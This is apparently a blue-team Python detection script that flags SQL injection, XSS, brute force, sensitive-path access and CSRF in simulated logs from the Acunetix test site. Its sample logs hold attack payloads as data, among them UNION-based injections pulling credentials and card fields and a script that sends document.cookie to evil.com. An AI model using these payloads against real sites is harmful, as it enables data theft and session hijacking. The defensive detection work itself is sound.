"""
PROJECT 03 - Security Monitoring & Incident Response
Target: http://testphp.vulnweb.com/ (Acunetix Intentionally Vulnerable App)
Detection Logic Script - SOC Blue Team
"""

from datetime import datetime
from collections import defaultdict

# ─────────────────────────────────────────────────────────
# SIMULATED LOG DATA — Based on real testphp.vulnweb.com 
# attack patterns observed during security assessment
# ─────────────────────────────────────────────────────────
SAMPLE_LOGS = [

    # === SCENARIO 1: SQL Injection on listproducts.php ===
    {"timestamp": "2024-02-20 09:01:00", "event": "HTTP_GET",  "ip": "10.0.0.55", "url": "/listproducts.php?cat=1'", "status": 500, "user_agent": "sqlmap/1.7"},
    {"timestamp": "2024-02-20 09:01:01", "event": "HTTP_GET",  "ip": "10.0.0.55", "url": "/listproducts.php?cat=1 ORDER BY 1--", "status": 200, "user_agent": "sqlmap/1.7"},
    {"timestamp": "2024-02-20 09:01:02", "event": "HTTP_GET",  "ip": "10.0.0.55", "url": "/listproducts.php?cat=1 ORDER BY 11--", "status": 200, "user_agent": "sqlmap/1.7"},
    {"timestamp": "2024-02-20 09:01:03", "event": "HTTP_GET",  "ip": "10.0.0.55", "url": "/listproducts.php?cat=1 ORDER BY 12--", "status": 500, "user_agent": "sqlmap/1.7"},
    {"timestamp": "2024-02-20 09:01:04", "event": "HTTP_GET",  "ip": "10.0.0.55", "url": "/listproducts.php?cat=1 UNION SELECT 1,user(),3,4,5,6,database(),8,version(),10,11--", "status": 200, "user_agent": "sqlmap/1.7"},
    {"timestamp": "2024-02-20 09:01:05", "event": "HTTP_GET",  "ip": "10.0.0.55", "url": "/artists.php?artist=-1 UNION SELECT 1,pass,cc FROM users WHERE uname='test'--", "status": 200, "user_agent": "sqlmap/1.7"},

    # === SCENARIO 2: XSS on search & listproducts ===
    {"timestamp": "2024-02-20 10:15:00", "event": "HTTP_GET",  "ip": "192.168.1.77", "url": "/listproducts.php?cat=<script>alert('XSS')</script>", "status": 200, "user_agent": "Mozilla/5.0"},
    {"timestamp": "2024-02-20 10:15:05", "event": "HTTP_POST", "ip": "192.168.1.77", "url": "/search.php", "body": "searchFor=<img src=x onerror=alert(1)>", "status": 200, "user_agent": "Mozilla/5.0"},
    {"timestamp": "2024-02-20 10:15:10", "event": "HTTP_POST", "ip": "192.168.1.77", "url": "/guestbook.php", "body": "name=<script>document.location='http://evil.com?c='+document.cookie</script>", "status": 200, "user_agent": "Mozilla/5.0"},

    # === SCENARIO 3: Brute Force on login.php ===
    {"timestamp": "2024-02-20 11:00:00", "event": "LOGIN_FAIL", "ip": "203.0.113.99", "url": "/login.php", "user": "admin", "status": 401},
    {"timestamp": "2024-02-20 11:00:05", "event": "LOGIN_FAIL", "ip": "203.0.113.99", "url": "/login.php", "user": "admin", "status": 401},
    {"timestamp": "2024-02-20 11:00:10", "event": "LOGIN_FAIL", "ip": "203.0.113.99", "url": "/login.php", "user": "admin", "status": 401},
    {"timestamp": "2024-02-20 11:00:15", "event": "LOGIN_FAIL", "ip": "203.0.113.99", "url": "/login.php", "user": "admin", "status": 401},
    {"timestamp": "2024-02-20 11:00:18", "event": "LOGIN_FAIL", "ip": "203.0.113.99", "url": "/login.php", "user": "admin", "status": 401},
    {"timestamp": "2024-02-20 11:00:22", "event": "LOGIN_SUCCESS", "ip": "203.0.113.99", "url": "/login.php", "user": "admin", "status": 200},

    # === SCENARIO 4: Directory Traversal / Sensitive File Access ===
    {"timestamp": "2024-02-20 12:00:00", "event": "HTTP_GET",  "ip": "10.0.0.88", "url": "/secured/phpinfo.php", "status": 200, "user_agent": "Mozilla/5.0"},
    {"timestamp": "2024-02-20 12:00:05", "event": "HTTP_GET",  "ip": "10.0.0.88", "url": "/admin/", "status": 200, "user_agent": "Mozilla/5.0"},
    {"timestamp": "2024-02-20 12:00:10", "event": "HTTP_GET",  "ip": "10.0.0.88", "url": "/CVS/Root", "status": 200, "user_agent": "dirbuster/1.0"},
    {"timestamp": "2024-02-20 12:00:15", "event": "HTTP_GET",  "ip": "10.0.0.88", "url": "/index.zip", "status": 200, "user_agent": "dirbuster/1.0"},
    {"timestamp": "2024-02-20 12:00:20", "event": "HTTP_GET",  "ip": "10.0.0.88", "url": "/.idea/workspace.xml", "status": 200, "user_agent": "dirbuster/1.0"},

    # === SCENARIO 5: CSRF via guestbook ===
    {"timestamp": "2024-02-20 13:00:00", "event": "HTTP_POST", "ip": "172.16.0.5", "url": "/guestbook.php", "body": "name=csrf_test&comment=hacked", "referer": "http://evil-site.com", "status": 200, "user_agent": "Mozilla/5.0"},
]

# ─────────────────────────────────────────────────────────
# DETECTION RULES
# ─────────────────────────────────────────────────────────

SQLI_PATTERNS = ["'", "ORDER BY", "UNION SELECT", "UNION ALL SELECT", "--", "1=1", "OR 17-7=10", "sqlmap"]
XSS_PATTERNS  = ["<script>", "onerror=", "alert(", "document.cookie", "document.location"]
SENSITIVE_PATHS = ["/secured/phpinfo.php", "/admin/", "/CVS/Root", "/CVS/",
                   "/.idea/", "/index.zip", "/_mmServerScripts/", "/crossdomain.xml"]


def detect_sqli(logs):
    """Rule 1: SQL Injection — detect SQLi patterns in URL params or POST body"""
    alerts = []
    for l in logs:
        url = l.get("url", "") + l.get("body", "")
        ua  = l.get("user_agent", "")
        matched = [p for p in SQLI_PATTERNS if p.lower() in url.lower() or p.lower() in ua.lower()]
        if matched:
            alerts.append({
                "rule":      "SQL_INJECTION",
                "severity":  "CRITICAL",
                "ip":        l["ip"],
                "url":       l.get("url"),
                "pattern":   matched[0],
                "timestamp": l["timestamp"],
                "mitre":     "T1190 — Exploit Public-Facing Application",
                "response":  "Block IP, WAF rule, patch parameterized queries, rotate DB credentials"
            })
    return alerts


def detect_xss(logs):
    """Rule 2: XSS — detect Cross-Site Scripting payloads in URL or POST body"""
    alerts = []
    for l in logs:
        data = l.get("url", "") + l.get("body", "")
        matched = [p for p in XSS_PATTERNS if p.lower() in data.lower()]
        if matched:
            alerts.append({
                "rule":      "CROSS_SITE_SCRIPTING",
                "severity":  "HIGH",
                "ip":        l["ip"],
                "url":       l.get("url"),
                "payload":   matched[0],
                "timestamp": l["timestamp"],
                "mitre":     "T1059.007 — JavaScript Injection",
                "response":  "Enable Content Security Policy (CSP), sanitize all inputs, HTMLencode output"
            })
    return alerts


def detect_brute_force(logs, threshold=5, window_seconds=60):
    """Rule 3: Brute Force — 5+ failed logins from same IP in 60s window"""
    alerts = []
    fails = [l for l in logs if l["event"] == "LOGIN_FAIL"]
    ip_times = defaultdict(list)
    for l in fails:
        ip_times[l["ip"]].append(datetime.strptime(l["timestamp"], "%Y-%m-%d %H:%M:%S"))

    for ip, times in ip_times.items():
        times.sort()
        for i in range(len(times)):
            window = [t for t in times[i:] if (t - times[i]).seconds <= window_seconds]
            if len(window) >= threshold:
                # Check if brute force succeeded
                success = any(l["event"] == "LOGIN_SUCCESS" and l["ip"] == ip for l in logs)
                alerts.append({
                    "rule":      "BRUTE_FORCE" + (" + ACCOUNT_COMPROMISE" if success else ""),
                    "severity":  "CRITICAL" if success else "HIGH",
                    "ip":        ip,
                    "endpoint":  "/login.php",
                    "attempts":  len(window),
                    "compromised": success,
                    "timestamp": str(times[i]),
                    "mitre":     "T1110 — Brute Force",
                    "response":  "Block IP, disable account, enforce MFA, audit session logs"
                })
                break
    return alerts


def detect_sensitive_path(logs):
    """Rule 4: Sensitive File/Directory Access — direct access to admin/config/CVS files"""
    alerts = []
    for l in logs:
        url = l.get("url", "")
        matched = [p for p in SENSITIVE_PATHS if url.startswith(p) or url == p]
        if matched and l.get("status") == 200:
            alerts.append({
                "rule":      "SENSITIVE_PATH_ACCESS",
                "severity":  "HIGH",
                "ip":        l["ip"],
                "url":       url,
                "path":      matched[0],
                "timestamp": l["timestamp"],
                "mitre":     "T1083 — File and Directory Discovery",
                "response":  "Restrict access via .htaccess/nginx config, disable directory indexing, remove exposed files"
            })
    return alerts


def detect_csrf(logs):
    """Rule 5: CSRF — POST requests with external/mismatched Referer header"""
    alerts = []
    trusted_domains = ["testphp.vulnweb.com"]
    for l in logs:
        if l["event"] == "HTTP_POST":
            referer = l.get("referer", "")
            if referer and not any(d in referer for d in trusted_domains):
                alerts.append({
                    "rule":      "CSRF_ATTEMPT",
                    "severity":  "MEDIUM",
                    "ip":        l["ip"],
                    "url":       l.get("url"),
                    "referer":   referer,
                    "timestamp": l["timestamp"],
                    "mitre":     "T1185 — Browser Session Hijacking",
                    "response":  "Implement CSRF tokens, validate Origin/Referer headers, SameSite cookie flag"
                })
    return alerts


# ─────────────────────────────────────────────────────────
# ALERT ENGINE
# ─────────────────────────────────────────────────────────
def run_detection_engine(logs):
    print("=" * 65)
    print("  SOC DETECTION ENGINE — testphp.vulnweb.com Assessment")
    print("  Target : http://testphp.vulnweb.com/")
    print("  Stack  : PHP 5.6 / MySQL / nginx 1.19.0")
    print("=" * 65)

    all_alerts = []
    all_alerts += detect_sqli(logs)
    all_alerts += detect_xss(logs)
    all_alerts += detect_brute_force(logs)
    all_alerts += detect_sensitive_path(logs)
    all_alerts += detect_csrf(logs)

    order = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3}
    all_alerts.sort(key=lambda x: order.get(x["severity"], 9))

    # Deduplicate by rule+ip (show unique combos for brevity)
    seen = set()
    deduped = []
    for a in all_alerts:
        key = (a["rule"].split("+")[0].strip(), a["ip"])
        if key not in seen:
            seen.add(key)
            deduped.append(a)

    print(f"\n  [!] {len(deduped)} UNIQUE ALERT TYPE(S) — {len(all_alerts)} total events\n")
    for i, alert in enumerate(deduped, 1):
        print(f"  ┌─ ALERT #{i} {'─'*40}")
        for k, v in alert.items():
            if k != "response":
                print(f"  │  {k.upper():<14}: {v}")
        print(f"  └─ RESPONSE     : {alert['response']}")
        print()

    print("=" * 65)
    print(f"  {len(logs)} log entries analyzed | {len(all_alerts)} total alerts generated")
    print("=" * 65)
    return all_alerts


if __name__ == "__main__":
    run_detection_engine(SAMPLE_LOGS)
